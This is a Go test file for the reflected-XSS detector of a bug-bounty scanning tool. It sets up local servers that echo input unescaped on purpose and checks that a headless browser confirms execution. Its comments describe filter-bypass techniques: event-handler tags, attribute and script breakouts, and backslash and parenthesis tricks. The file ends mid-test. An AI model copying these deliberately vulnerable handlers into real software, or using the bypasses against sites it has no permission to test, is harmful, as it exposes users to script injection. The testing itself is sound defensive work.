package reflectedxss

import (
	"context"
	"encoding/json"
	"fmt"
	gohtml "html"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"regexp"
	"strings"
	"sync"
	"testing"

	"bbtool/internal/modules/apischema"
	"bbtool/internal/modules/xssverify"
)

// sharedVerifier is launched once for the whole test binary (real
// browser launches cost real time -- ~0.5-0.8s each -- and this file
// has many tests that need one) and reused by every test that expects
// a genuinely-vulnerable fixture to come back Exploited:true, i.e. with
// headless execution actually confirmed. Nil (and every such test
// skipped) if no browser could launch in this environment, same
// graceful-degradation convention as demobrowser_test.go/
// authcrawl_test.go's own per-test Launch-or-skip pattern.
var sharedVerifier *xssverify.Verifier

func TestMain(m *testing.M) {
	v, err := xssverify.Launch(context.Background(), 2)
	if err == nil {
		sharedVerifier = v
	}
	code := m.Run()
	sharedVerifier.Close()
	os.Exit(code)
}

func verifierOrSkip(t *testing.T) *xssverify.Verifier {
	t.Helper()
	if sharedVerifier == nil {
		t.Skip("could not launch a real browser in this environment")
	}
	return sharedVerifier
}

// newFakeVulnerableServer echoes the "q" query param and "comment"
// form field directly into the HTML body, unescaped -- a real
// reflected-XSS bug.
func newFakeVulnerableServer(t *testing.T) *httptest.Server {
	t.Helper()
	mux := http.NewServeMux()
	mux.HandleFunc("/search", func(w http.ResponseWriter, r *http.Request) {
		q := r.URL.Query().Get("q")
		fmt.Fprintf(w, `<html><body>You searched for: %s</body></html>`, q)
	})
	mux.HandleFunc("/comment", func(w http.ResponseWriter, r *http.Request) {
		r.ParseForm()
		fmt.Fprintf(w, `<html><body>Comment: %s</body></html>`, r.FormValue("comment"))
	})
	return httptest.NewServer(mux)
}

// newFakeSafeServer HTML-escapes everything it reflects.
func newFakeSafeServer(t *testing.T) *httptest.Server {
	t.Helper()
	mux := http.NewServeMux()
	mux.HandleFunc("/search", func(w http.ResponseWriter, r *http.Request) {
		q := r.URL.Query().Get("q")
		fmt.Fprintf(w, `<html><body>You searched for: %s</body></html>`, htmlEscape(q))
	})
	return httptest.NewServer(mux)
}

func htmlEscape(s string) string {
	r := strings.NewReplacer("&", "&amp;", "<", "&lt;", ">", "&gt;", `"`, "&quot;", "'", "&#39;")
	return r.Replace(s)
}

func TestTest_ConfirmsReflectedXSSViaQueryParam(t *testing.T) {
	srv := newFakeVulnerableServer(t)
	defer srv.Close()
	verifier := verifierOrSkip(t)

	findings := Test(context.Background(), newClient(context.Background()), srv.URL+"/search?q=hello", "", verifier, nil, func(string) {}, nil)
	if len(findings) == 0 {
		t.Fatal("expected a reflected-XSS finding, got none")
	}
	if !findings[0].Exploited {
		t.Error("expected Exploited=true for a headless-execution-confirmed reflected XSS")
	}
	if findings[0].Severity != SeverityCritical {
		t.Errorf("severity = %q, want %q for a headless-execution-confirmed finding", findings[0].Severity, SeverityCritical)
	}
	if !strings.Contains(findings[0].Title, "query parameter q") {
		t.Errorf("expected title to name the vulnerable param, got: %s", findings[0].Title)
	}
}

// scriptTagOnlyFilterRe mirrors a real, documented filter shape --
// github.com/digininja/DVWA/blob/master/vulnerabilities/xss_r/source/high.php's
// own regex on its "name" query parameter: strips any tag whose name
// loosely matches s-c-r-i-p-t letter by letter
// (`preg_replace('/<(.*)s(.*)c(.*)r(.*)i(.*)p(.*)t/i', ”, $_GET['name'])`),
// with NO other check at all (no htmlspecialchars, no strip_tags).
// Confirmed against DVWA's own published source, not guessed -- the
// exact same regex already found on the stored-XSS side.
var scriptTagOnlyFilterRe = regexp.MustCompile(`(?i)<(.*)s(.*)c(.*)r(.*)i(.*)p(.*)t`)

// newFakeScriptTagOnlyFilteredServer simulates that exact filter
// shape: a bare marker tag, or any tag/event-handler NOT shaped like
// "<...script", reflects completely unescaped -- but a real
// "<script>...</script>" execution probe gets silently stripped, even
// though the parameter is otherwise wide open.
func newFakeScriptTagOnlyFilteredServer(t *testing.T) *httptest.Server {
	t.Helper()
	mux := http.NewServeMux()
	mux.HandleFunc("/search", func(w http.ResponseWriter, r *http.Request) {
		q := scriptTagOnlyFilterRe.ReplaceAllString(r.URL.Query().Get("q"), "")
		fmt.Fprintf(w, `<html><body>You searched for: %s</body></html>`, q)
	})
	return httptest.NewServer(mux)
}

// TestTest_EscalatesToCriticalViaNonScriptExecProbeWhenScriptTagIsFiltered
// locks in a real, live-caught bug (2026-09-30, a real DVWA "High"
// security-level reflected-XSS target): the baseline marker correctly
// proved the parameter completely unescaped (a bare tag survives), but
// re-verification used to try ONLY a "<script>...</script>" execution
// probe -- which this exact, real filter shape strips, even though it
// leaves every other tag/event-handler completely untouched -- so a
// fully real, exploitable bug was permanently stuck at
// Severity:Medium/Exploited:false, for a reason that has nothing to do
// with whether it actually executes. execPayloadFor/testQueryParams'
// own candidate loop must fall through to xssverify's OTHER candidate
// shapes (img/onerror, svg/onload, ...) and report Critical/
// Exploited:true once one of them gets through -- proven here against
// the filter's own exact regex, not a guess at what it might do.
func TestTest_EscalatesToCriticalViaNonScriptExecProbeWhenScriptTagIsFiltered(t *testing.T) {
	srv := newFakeScriptTagOnlyFilteredServer(t)
	defer srv.Close()
	verifier := verifierOrSkip(t)

	// Sanity-check the fixture's own premise first: a real "<script>"
	// probe really does get stripped by this exact filter, or this test
	// would prove nothing about the fallback specifically.
	stripped := scriptTagOnlyFilterRe.ReplaceAllString("<script>window.x=true</script>", "")
	if strings.Contains(stripped, "script") {
		t.Fatalf("test setup issue: expected the fixture's own filter to strip a real <script> tag, got %q", stripped)
	}

	findings := Test(context.Background(), newClient(context.Background()), srv.URL+"/search?q=hello", "", verifier, nil, func(string) {}, nil)
	if len(findings) == 0 {
		t.Fatal("expected a reflected-XSS finding via the non-script execution-probe fallback, got none")
	}
	if !findings[0].Exploited || findings[0].Severity != SeverityCritical {
		t.Errorf("expected Severity:Critical/Exploited:true once a non-script probe confirmed real execution, got %+v", findings[0])
	}
}

// TestTest_OnFindingFiresImmediatelyNotAfterWholeBattery locks in a
// real, live-caught bug (2026-09-30, the same shape already fixed in
// cmdinjection.Test earlier this session): Test used to only ever
// report findings via its own return value, which doesn't come back
// until EVERY remaining check (path segments, every other form field,
// three separate AngularJS CSTI passes, dangling markup's own OOB
// wait) has also finished. On a page where those remaining checks take
// real time (a real network round trip per headless-browser
// verification), an ALREADY-CONFIRMED, Critical finding from the very
// FIRST query parameter sat completely invisible for however long the
// rest of Test took. onFinding must fire the INSTANT a parameter
// confirms, not after the whole call returns -- verified here by
// asserting it fires before Test's own return.
func TestTest_OnFindingFiresImmediatelyNotAfterWholeBattery(t *testing.T) {
	srv := newFakeVulnerableServer(t)
	defer srv.Close()
	verifier := verifierOrSkip(t)

	var fired bool
	var firedTitle string
	onFinding := func(f Finding) {
		fired = true
		firedTitle = f.Title
	}

	findings := Test(context.Background(), newClient(context.Background()), srv.URL+"/search?q=hello", "", verifier, nil, func(string) {}, onFinding)

	if !fired {
		t.Fatal("onFinding never fired")
	}
	if len(findings) == 0 {
		t.Fatal("expected Test's own return value to still include the finding too")
	}
	if firedTitle != findings[0].Title {
		t.Errorf("onFinding's own finding (title %q) doesn't match the one Test returned (title %q)", firedTitle, findings[0].Title)
	}
}

// TestTest_ConfirmsReflectedXSSViaCanonicalLinkTag locks in coverage
// for PortSwigger Web Security Academy's "Reflected XSS in canonical
// link tag" lab: the value is reflected into a <head>-only <link
// rel="canonical" href="..."> element, a sink most manual testers skip
// scanning since nothing in <head> renders visibly. reflectedConfirmed/
// insideAttributeValue are markup-position-agnostic (they walk the
// nearest enclosing tag's own text, not caring which tag or DOM region
// it's in), so the existing double-quoted attribute-breakout variant
// should already fire here with no new payload logic -- this test
// exists to lock that in with a regression test rather than leave it
// unverified.
func TestTest_ConfirmsReflectedXSSViaCanonicalLinkTag(t *testing.T) {
	mux := http.NewServeMux()
	mux.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) {
		fmt.Fprintf(w, `<html><head><link rel="canonical" href="https://example.com/?utm=%s"></head><body>Home</body></html>`, r.URL.Query().Get("utm"))
	})
	srv := httptest.NewServer(mux)
	defer srv.Close()
	verifier := verifierOrSkip(t)

	findings := Test(context.Background(), newClient(context.Background()), srv.URL+"/?utm=x", "", verifier, nil, func(string) {}, nil)
	if len(findings) == 0 {
		t.Fatal("expected a reflected-XSS finding via the canonical <link> tag's href attribute, got none")
	}
	if !findings[0].Exploited {
		t.Error("expected Exploited=true for a headless-execution-confirmed reflected XSS")
	}
}

// htmlEscapeAnglesOnly mimics a common real-world (and PortSwigger Web
// Security Academy lab "Reflected XSS into attribute with angle
// brackets HTML-encoded") filter mistake: encoding "<"/">" but leaving
// the quote character completely untouched.
func htmlEscapeAnglesOnly(s string) string {
	r := strings.NewReplacer("<", "&lt;", ">", "&gt;")
	return r.Replace(s)
}

// TestTest_ConfirmsReflectedXSSViaAttributeEventHandlerBreakout locks
// in coverage for the exact PortSwigger Web Security Academy lab found
// live missing this coverage (2026-09-26): "Reflected XSS into
// attribute with angle brackets HTML-encoded". Every tag-based variant
// requires a literal "<...>" to survive, but this fixture encodes
// angle brackets specifically while leaving the quote character raw --
// exactly what makes those variants structurally unable to confirm
// here, and exactly what attrEventHandlerDoubleQuoteBuild/
// attrEventHandlerConfirm exist for.
func TestTest_ConfirmsReflectedXSSViaAttributeEventHandlerBreakout(t *testing.T) {
	mux := http.NewServeMux()
	mux.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) {
		search := r.URL.Query().Get("search")
		fmt.Fprintf(w, `<html><body><input type=text name=search value="%s"></body></html>`, htmlEscapeAnglesOnly(search))
	})
	srv := httptest.NewServer(mux)
	defer srv.Close()
	verifier := verifierOrSkip(t)

	findings := Test(context.Background(), newClient(context.Background()), srv.URL+"/?search=x", "", verifier, nil, func(string) {}, nil)
	if len(findings) == 0 {
		t.Fatal("expected a reflected-XSS finding via the attribute event-handler breakout, got none")
	}
	if !findings[0].Exploited {
		t.Error("expected Exploited=true for a headless-execution-confirmed reflected XSS")
	}
	if findings[0].Severity != SeverityCritical {
		t.Errorf("severity = %q, want %q for a headless-execution-confirmed finding", findings[0].Severity, SeverityCritical)
	}
}

// TestTest_ConfirmsReflectedXSSViaPathSegment covers HackerOne reports
// #1051373 (Reddit) and #766633 (Pixiv): the payload is injected as a
// raw URL PATH segment, not a query parameter or form field -- a page
// with neither (a bare route-not-found-style page) previously got zero
// reflected-XSS coverage at all, since testQueryParams/testForm never
// touch the path.
func TestTest_ConfirmsReflectedXSSViaPathSegment(t *testing.T) {
	mux := http.NewServeMux()
	mux.HandleFunc("/verification/", func(w http.ResponseWriter, r *http.Request) {
		seg := strings.TrimPrefix(r.URL.Path, "/verification/")
		fmt.Fprintf(w, `<html><body>Unknown verification code: %s</body></html>`, seg)
	})
	srv := httptest.NewServer(mux)
	defer srv.Close()
	verifier := verifierOrSkip(t)

	findings := Test(context.Background(), newClient(context.Background()), srv.URL+"/verification/abc123", "", verifier, nil, func(string) {}, nil)
	if len(findings) == 0 {
		t.Fatal("expected a reflected-XSS finding via the path segment, got none")
	}
	if !findings[0].Exploited {
		t.Error("expected Exploited=true for a headless-execution-confirmed reflected XSS")
	}
	if !strings.Contains(findings[0].Title, "path segment") {
		t.Errorf("expected title to mention the path segment, got: %s", findings[0].Title)
	}
}

// TestTest_PathSegmentSafeServerProducesNoFinding is the negative
// control: a server that HTML-escapes the path segment before echoing
// it must produce no path-segment finding.
func TestTest_PathSegmentSafeServerProducesNoFinding(t *testing.T) {
	mux := http.NewServeMux()
	mux.HandleFunc("/verification/", func(w http.ResponseWriter, r *http.Request) {
		seg := strings.TrimPrefix(r.URL.Path, "/verification/")
		fmt.Fprintf(w, `<html><body>Unknown verification code: %s</body></html>`, htmlEscape(seg))
	})
	srv := httptest.NewServer(mux)
	defer srv.Close()

	findings := Test(context.Background(), newClient(context.Background()), srv.URL+"/verification/abc123", "", nil, nil, func(string) {}, nil)
	for _, f := range findings {
		if strings.Contains(f.Title, "path segment") {
			t.Errorf("expected no path-segment finding against a properly-escaping server, got: %s", f.Title)
		}
	}
}

func TestTest_ConfirmsReflectedXSSViaFormField(t *testing.T) {
	srv := newFakeVulnerableServer(t)
	defer srv.Close()

	verifier := verifierOrSkip(t)
	body := `<html><body><form method="POST" action="/comment"><input name="comment" value=""></form></body></html>`
	findings := Test(context.Background(), newClient(context.Background()), srv.URL+"/comment", body, verifier, nil, func(string) {}, nil)
	if len(findings) == 0 {
		t.Fatal("expected a reflected-XSS finding via the form field, got none")
	}
	if !findings[0].Exploited {
		t.Error("expected Exploited=true for a headless-execution-confirmed reflected XSS (POST form -- exercises ConfirmFormSubmit's auto-submit-form technique)")
	}
}

// newStickyFormServer simulates a real, live-caught server shape
// (2026-10-08, sipower.us): a classic "sticky form" contact page that
// echoes a submitted field's raw value back, UNESCAPED, only on its own
// validation-error redisplay path -- when every other required field
// (Name/CompanyName/Telephone/Email) is present, the submission is
// accepted and a generic success page is shown that never echoes
// anything back at all. Confirmed directly against the real target,
// side by side: the identical payload in the identical field produced
// zero reflection with every bystander field filled in, and confirmed
// unescaped reflection with them left empty.
func newStickyFormServer(t *testing.T) *httptest.Server {
	t.Helper()
	return httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		r.ParseForm()
		for _, required := range []string{"Name", "CompanyName", "Telephone", "Email"} {
			if strings.TrimSpace(r.FormValue(required)) == "" {
				fmt.Fprintf(w, `<html><body><div class="errors">The following errors were found, please rectify before continuing: %s is required</div>`+
					`<textarea name="Message">%s</textarea></body></html>`, required, r.FormValue("Message"))
				return
			}
		}
		fmt.Fprint(w, `<html><body>Thank you for your enquiry.</body></html>`)
	}))
}

// TestTest_ConfirmsReflectedXSSOnlyOnValidationErrorRedisplay is the
// real fix for the gap newStickyFormServer's own doc comment describes:
// before this fix, testForm only ever tried ONE bystander-field
// strategy (every other field filled with a realistic, validation-
// passing value), which drives a sticky-form server like this one
// straight into its success path -- the one path that never echoes
// anything back -- so the genuinely reflected Message field was never
// actually reached at all.
func TestTest_ConfirmsReflectedXSSOnlyOnValidationErrorRedisplay(t *testing.T) {
	srv := newStickyFormServer(t)
	defer srv.Close()

	verifier := verifierOrSkip(t)
	body := `<html><body><form method="POST" action="/contact">` +
		`<input name="Name" type="text"><input name="CompanyName" type="text">` +
		`<input name="Telephone" type="text"><input name="Email" type="text">` +
		`<textarea name="Message"></textarea><input name="Submit" type="submit" value="Submit"></form></body></html>`
	findings := Test(context.Background(), newClient(context.Background()), srv.URL+"/contact", body, verifier, nil, func(string) {}, nil)
	if len(findings) == 0 {
		t.Fatal("expected a reflected-XSS finding via the Message field's validation-error redisplay path, got none")
	}
	foundMessage := false
	for _, f := range findings {
		if strings.Contains(f.Title, "field Message") {
			foundMessage = true
			if !f.Exploited {
				t.Errorf("expected Exploited=true (headless execution confirmed via the textarea-breakout variant), got %+v", f)
			}
		}
	}
	if !foundMessage {
		t.Errorf("expected a finding for field Message specifically, got: %+v", findings)
	}
}

// TestReflectedConfirmed_BreakoutPrefixMustBeAdjacentToTag covers a
// real false-positive risk in the two attribute-breakout payload
// variants: HTML angle brackets sitting inside a quoted attribute
// value are inert text, not markup, to a real browser. A template that
// HTML-escapes the quote character (blocking the real breakout) but
// fails to escape "<"/">" would leave the tag sitting unescaped-but-
// inert a few characters after where the (now-escaped, harmless)
// breakout prefix landed -- reflectedConfirmed must require the
// breakout prefix immediately adjacent to the tag, not merely that the
// tag reappears somewhere in the body.
func TestReflectedConfirmed_BreakoutPrefixMustBeAdjacentToTag(t *testing.T) {
	marker := "abc123"
	breakoutPayload := `">` + tag(marker)

	// The quote got escaped (&quot;) but the ">"+tag survived unescaped
	// right after it -- the prefix is NOT adjacent to the tag (an
	// escaped &quot; sits between them), so this must NOT confirm.
	inertBody := `<html><body><input value="&quot;>` + tag(marker) + `"></body></html>`
	if reflectedConfirmed(inertBody, "text/html", breakoutPayload) {
		t.Error("expected no confirmation when the breakout prefix isn't adjacent to the tag (quote was escaped, breakout never happened)")
	}

	// A genuinely vulnerable template: no escaping at all, so the exact
	// contiguous payload (prefix immediately followed by the tag) comes
	// back verbatim -- this MUST confirm.
	vulnerableBody := `<html><body><input value="` + breakoutPayload + `"></body></html>`
	if !reflectedConfirmed(vulnerableBody, "text/html", breakoutPayload) {
		t.Error("expected confirmation when the exact contiguous breakout prefix + tag comes back unescaped")
	}
}

// TestReflectedConfirmed_UnquotedAttributeValueIsNotRealContext locks in
// a real false-positive gap: an UNQUOTED attribute value is terminated
// by the first unescaped ">", so a bare (no-breakout-prefix) marker
// landing right after "attrname=" with no quote in between never opens
// a new element -- the marker's own trailing ">" closes both the
// attribute value and the enclosing tag in one step. insideAttributeValue
// must recognize this the same way it already recognizes a still-open
// QUOTED attribute value.
func TestReflectedConfirmed_UnquotedAttributeValueIsNotRealContext(t *testing.T) {
	marker := "abc123"
	bareTag := tag(marker)

	// Unquoted attribute value: "<div id=<bbtool-xss-abc123>>" -- the
	// marker's own ">" closes the id attribute AND the div tag; no new
	// element is ever created.
	inertBody := `<html><body><div id=` + bareTag + `></div></body></html>`
	if reflectedConfirmed(inertBody, "text/html", bareTag) {
		t.Error("expected no confirmation for a bare marker landing inside an unquoted attribute value")
	}

	// Genuinely vulnerable: the marker sits in real HTML text content,
	// not inside any attribute -- must still confirm.
	vulnerableBody := `<html><body>` + bareTag + `</body></html>`
	if !reflectedConfirmed(vulnerableBody, "text/html", bareTag) {
		t.Error("expected confirmation for a marker reflected as real HTML text content")
	}
}

// TestInsideAttributeValue_EarlierApostropheDoesNotCorruptLaterAttributeParity
// locks in a real false-positive-by-design bug found in the OLD
// implementation: it counted total quote characters across the WHOLE
// tag (from its own "<" up to the match position) and OR'd the two
// counts together, rather than tracking real quote state per attribute.
// A completely ordinary, already-closed double-quoted attribute
// containing a natural apostrophe (title="Editor's choice") flips the
// accumulated single-quote parity, corrupting the answer for a
// COMPLETELY UNRELATED later attribute in the same tag.
func TestInsideAttributeValue_EarlierApostropheDoesNotCorruptLaterAttributeParity(t *testing.T) {
	marker := "abc123"
	bareTag := tag(marker)

	// The marker sits inside data-x='...', a genuinely still-open
	// SINGLE-quoted attribute value -- inert, real markup is never
	// created here. The OLD code counted 1 apostrophe (from title) + 1
	// opening single-quote (data-x's own) = 2 single quotes total, an
	// EVEN count, so it wrongly concluded "not inside" (a fabricated
	// finding) -- purely because of the earlier, totally unrelated
	// apostrophe. The double-quote count is also even (title's own
	// open+close), so neither old counter ever flagged this as inside.
	body := `<html><body><input title="Editor's choice" data-x='` + bareTag + `'></body></html>`
	idx := strings.Index(body, bareTag)
	if idx == -1 {
		t.Fatal("test setup error: marker not found in fixture body")
	}
	if !insideAttributeValue(body, idx) {
		t.Error("expected the marker to be recognized as still inside data-x's own open single-quoted value, despite an earlier, unrelated apostrophe in a different, already-closed attribute")
	}
}

// TestInsideAttributeValue_EarlierLiteralAngleBracketDoesNotSuppressLaterMatch
// locks in the mirror-image bug: the OLD code's own "does `between`
// contain any '>' at all" bail-out fired on a literal, unescaped ">"
// character sitting INSIDE an earlier, already-open double-quoted
// attribute value (title="1 > 0", ordinary comparison text) --
// wrongly concluding the tag's own real closing bracket had already
// been passed, and suppressing a genuinely real match in a LATER
// attribute that was actually still open and inert.
func TestInsideAttributeValue_EarlierLiteralAngleBracketDoesNotSuppressLaterMatch(t *testing.T) {
	marker := "abc123"
	bareTag := tag(marker)

	body := `<html><body><input title="1 > 0" data-x='` + bareTag + `'></body></html>`
	idx := strings.Index(body, bareTag)
	if idx == -1 {
		t.Fatal("test setup error: marker not found in fixture body")
	}
	if !insideAttributeValue(body, idx) {
		t.Error("expected the marker to be recognized as still inside data-x's own open single-quoted value, despite an earlier attribute's own value containing a literal '>' character")
	}

	// Negative control: once the tag's REAL closing ">" (outside any
	// open quote) is actually reached, a marker in genuine HTML text
	// content afterward must still be recognized as real markup, not
	// swallowed by the fix.
	vulnerableBody := `<html><body><input title="1 > 0" data-x='safe'>` + bareTag + `</body></html>`
	vulnIdx := strings.Index(vulnerableBody, bareTag)
	if vulnIdx == -1 {
		t.Fatal("test setup error: marker not found in vulnerable fixture body")
	}
	if insideAttributeValue(vulnerableBody, vulnIdx) {
		t.Error("expected the marker sitting in real HTML text content after the tag's own real closing '>' to NOT be reported as inside an attribute value")
	}
}

// TestReflectedConfirmed_ScriptContextBreakout covers the new variant
// at the unit level: the payload's own leading "</script>" is designed
// to be consumed by stripNonExecutableRegions (that IS the breakout),
// so confirmation must look for just the tag that follows it, not the
// whole payload string, which would never survive stripping even in
// the genuinely vulnerable case.
func TestReflectedConfirmed_ScriptContextBreakout(t *testing.T) {
	marker := "abc123"
	payload := "</script>" + tag(marker)

	// Genuinely vulnerable: raw, unescaped reflection inside a real
	// still-open <script> block -- the injected "</script>" closes it
	// early (stripNonExecutableRegions consumes exactly up through
	// that), leaving the tag as real, unstripped markup afterward.
	vulnerableBody := `<html><body><script>var x = "` + payload + `";</script></body></html>`
	if !reflectedConfirmed(vulnerableBody, "text/html", payload) {
		t.Error("expected confirmation when the script block is closed early by an unescaped </script>, leaving the tag as real markup")
	}

	// Safe: HTML-escaped, so the raw "</script>" bytes never reach the
	// browser's parser -- the whole script block (including the escaped
	// payload text) gets stripped as ONE unit, and the tag never
	// appears as real markup at all.
	safeBody := `<html><body><script>var x = "` + htmlEscape(payload) + `";</script></body></html>`
	if reflectedConfirmed(safeBody, "text/html", payload) {
		t.Error("expected no confirmation when the value is HTML-escaped before being embedded in the script block")
	}
}

func TestTest_NoFindingWhenResponseIsHTMLEscaped(t *testing.T) {
	srv := newFakeSafeServer(t)
	defer srv.Close()

	findings := Test(context.Background(), newClient(context.Background()), srv.URL+"/search?q=hello", "", nil, nil, func(string) {}, nil)
	if len(findings) != 0 {
		t.Errorf("expected no finding against a properly-escaping app, got: %+v", findings)
	}
}

// TestTest_NoFindingWhenReflectedInsideScriptBlock guards against a
// page that reflects the parameter value inside a <script> block (e.g.
// seeding a JS variable) rather than into rendered HTML -- a bare tag
// with no breakout never becomes a real DOM element there, so it must
// not count as confirmed XSS even though the literal marker string is
// present. This fixture HTML-escapes the value (real defensive coding,
// and also what actually defeats the script-context-breakout variant
// below -- a real browser's HTML parser scans for the literal raw byte
// sequence "</script" to find where a script element ends, BEFORE any
// entity-decoding happens, so "&lt;/script&gt;" never closes the tag
// early regardless of what's inside the JS string).
func TestTest_NoFindingWhenReflectedInsideScriptBlock(t *testing.T) {
	mux := http.NewServeMux()
	mux.HandleFunc("/search", func(w http.ResponseWriter, r *http.Request) {
		q := r.URL.Query().Get("q")
		fmt.Fprintf(w, `<html><body><script>var lastQuery = "%s";</script></body></html>`, htmlEscape(q))
	})
	srv := httptest.NewServer(mux)
	defer srv.Close()

	findings := Test(context.Background(), newClient(context.Background()), srv.URL+"/search?q=hello", "", nil, nil, func(string) {}, nil)
	if len(findings) != 0 {
		t.Errorf("expected no finding for a marker reflected only inside a properly-escaped <script> block, got: %+v", findings)
	}
}

// TestTest_ConfirmsReflectedXSSViaScriptContextBreakout locks in the
// script-context-breakout payload variant (HackerOne #840759, #846338,
// generalized): a value reflected raw/unescaped inside a <script>
// block lets "</script>" close the block early at the HTML-parser
// level -- a real browser's parser looks for the literal byte sequence
// "</script" to end the element regardless of JS-string quoting -- so
// whatever text follows renders as real, independent markup. The OLD
// bare-tag variant alone can't catch this (its tag would just sit as
// inert text inside the still-open script block); only the new
// "</script>"-prefixed variant can.
func TestTest_ConfirmsReflectedXSSViaScriptContextBreakout(t *testing.T) {
	mux := http.NewServeMux()
	mux.HandleFunc("/search", func(w http.ResponseWriter, r *http.Request) {
		q := r.URL.Query().Get("q")
		fmt.Fprintf(w, `<html><body><script>var lastQuery = "%s";</script></body></html>`, q) // deliberately NO escaping -- the real vulnerable shape
	})
	srv := httptest.NewServer(mux)
	defer srv.Close()
	verifier := verifierOrSkip(t)

	findings := Test(context.Background(), newClient(context.Background()), srv.URL+"/search?q=hello", "", verifier, nil, func(string) {}, nil)
	if len(findings) == 0 {
		t.Fatal("expected a reflected-XSS finding via script-context breakout, got none")
	}
	if !findings[0].Exploited {
		t.Error("expected Exploited=true for a headless-execution-confirmed script-context-breakout XSS")
	}
	if !strings.Contains(findings[0].Evidence, "</script>") {
		t.Errorf("expected evidence to show the script-breakout payload, got: %s", findings[0].Evidence)
	}
}

// TestTest_ConfirmsReflectedXSSInJavaScriptURLWithParensBlocked locks
// in PortSwigger Web Security Academy's "Reflected XSS in a JavaScript
// URL with some characters blocked" lab: the value becomes the entire
// javascript: URL body of an anchor's href, and the server strips
// parentheses from it -- every OTHER JS-context variant's payload
// contains a parenthesized marker call ("bbtoolxssMARKER()") and gets
// silently mangled by that same filter here, exactly simulating the
// real lab's constraint; only the parenthesis-free tagged-template-
// literal variant's payload survives intact.
func TestTest_ConfirmsReflectedXSSInJavaScriptURLWithParensBlocked(t *testing.T) {
	mux := http.NewServeMux()
	mux.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) {
		q := r.URL.Query().Get("returnUrl")
		q = strings.NewReplacer("(", "", ")", "").Replace(q) // simulates the lab's parentheses filter
		fmt.Fprintf(w, `<html><body><a id="backLink" href="javascript:%s">Back</a></body></html>`, q)
	})
	srv := httptest.NewServer(mux)
	defer srv.Close()
	verifier := verifierOrSkip(t)

	findings := Test(context.Background(), newClient(context.Background()), srv.URL+"/?returnUrl=x", "", verifier, nil, func(string) {}, nil)
	if len(findings) == 0 {
		t.Fatal("expected a reflected-XSS finding via the parenthesis-free JavaScript URL variant, got none")
	}
	var exploited bool
	for _, f := range findings {
		if f.Exploited {
			exploited = true
		}
	}
	if !exploited {
		t.Errorf("expected at least one Exploited=true finding for a headless-execution-confirmed reflected XSS, got: %+v", findings)
	}
}

// TestTest_NoFindingWhenResponseIsJSON guards the other real false-
// positive direction: a JSON API that reflects the param verbatim as
// a string value is never parsed as HTML by any browser, so it must
// not be reported even if the raw bytes technically contain the tag
// (Go's encoding/json wouldn't literally do this -- it escapes "<" --
// but a hand-rolled JSON-ish response, or any non-HTML content type,
// should still be rejected by the Content-Type check alone).
func TestTest_NoFindingWhenResponseIsJSON(t *testing.T) {
	mux := http.NewServeMux()
	mux.HandleFunc("/search", func(w http.ResponseWriter, r *http.Request) {
		q := r.URL.Query().Get("q")
		w.Header().Set("Content-Type", "application/json")
		fmt.Fprintf(w, `{"query": "%s"}`, q)
	})
	srv := httptest.NewServer(mux)
	defer srv.Close()

	findings := Test(context.Background(), newClient(context.Background()), srv.URL+"/search?q=hello", "", nil, nil, func(string) {}, nil)
	if len(findings) != 0 {
		t.Errorf("expected no finding for a non-HTML JSON response, got: %+v", findings)
	}
}

// TestTest_CSPBlockedExecutionDowngradesToMediumUnconfirmed is the
// core behavior this whole headless-verification feature exists for:
// a target that reflects the marker completely unescaped (the source-
// level heuristic confirms) but serves a real Content-Security-Policy
// blocking inline scripts must NOT be reported as a fully proven,
// Exploited:true exploit -- the injected script genuinely never runs.
// Still reported (unescaped reflection is a real bug), but at
// SeverityMedium/Exploited:false, honestly labeled unconfirmed.
func TestTest_CSPBlockedExecutionDowngradesToMediumUnconfirmed(t *testing.T) {
	mux := http.NewServeMux()
	mux.HandleFunc("/search", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Security-Policy", "script-src 'none'")
		q := r.URL.Query().Get("q")
		fmt.Fprintf(w, `<html><body>You searched for: %s</body></html>`, q)
	})
	srv := httptest.NewServer(mux)
	defer srv.Close()
	verifier := verifierOrSkip(t)

	findings := Test(context.Background(), newClient(context.Background()), srv.URL+"/search?q=hello", "", verifier, nil, func(string) {}, nil)
	if len(findings) == 0 {
		t.Fatal("expected a finding for the unescaped reflection itself, got none")
	}
	if findings[0].Exploited {
		t.Error("expected Exploited=false -- the CSP genuinely blocks the injected script from running")
	}
	if findings[0].Severity != SeverityMedium {
		t.Errorf("severity = %q, want %q for a heuristic-only, execution-unconfirmed finding", findings[0].Severity, SeverityMedium)
	}
}

// TestTest_NilVerifierDowngradesToMediumUnconfirmed proves a scan with
// no available headless browser at all (Launch failed for this scan)
// still reports the heuristic-confirmed finding -- never silently
// drops it -- but at the same conservative, unconfirmed severity as
// the CSP case above, never the old unconditional High/Exploited:true.
// TestTest_ConfirmsReflectedXSSViaJSBackslashBypass locks in PortSwigger
// Web Security Academy's "Reflected XSS into a JavaScript string with
// single quote and backslash escaped" lab technique end to end, against
// a real headless browser. The fixture's escaper (ReplaceAll("'",
// "\\'")) is exactly the common, NAIVE real-world shape: it correctly
// blocks the plain single-quote-breakout payload (a lone "'" becomes
// "\'", a properly-escaped, inert quote) -- proving jsConfirm's weak
// static substring match alone would have wrongly reported THAT variant
// (the escaped text still literally contains the un-prefixed payload as
// a substring) if requireExecProof didn't gate it behind real headless
// confirmation first. But prepending the payload's OWN backslash (the
// "JS string context, backslash-prepended single-quote bypass" variant)
// defeats it: the escaper's own backslash pairs with the attacker's,
// leaving the quote unescaped after all -- this one variant is the
// ONLY one of the five new JS-context variants that can actually
// execute against this exact fixture, so a real Exploited:true finding
// here is genuine, specific proof the bypass technique works, not a
// coincidence of some other variant firing first.
func TestTest_ConfirmsReflectedXSSViaJSBackslashBypass(t *testing.T) {
	mux := http.NewServeMux()
	mux.HandleFunc("/search", func(w http.ResponseWriter, r *http.Request) {
		q := r.URL.Query().Get("q")
		escaped := strings.ReplaceAll(q, "'", "\\'")
		fmt.Fprintf(w, `<html><body><script>var lastQuery = '%s';</script></body></html>`, escaped)
	})
	srv := httptest.NewServer(mux)
	defer srv.Close()
	verifier := verifierOrSkip(t)

	findings := Test(context.Background(), newClient(context.Background()), srv.URL+"/search?q=hello", "", verifier, nil, func(string) {}, nil)
	var found *Finding
	for i := range findings {
		if findings[i].Exploited && strings.Contains(findings[i].Title, "query parameter q") {
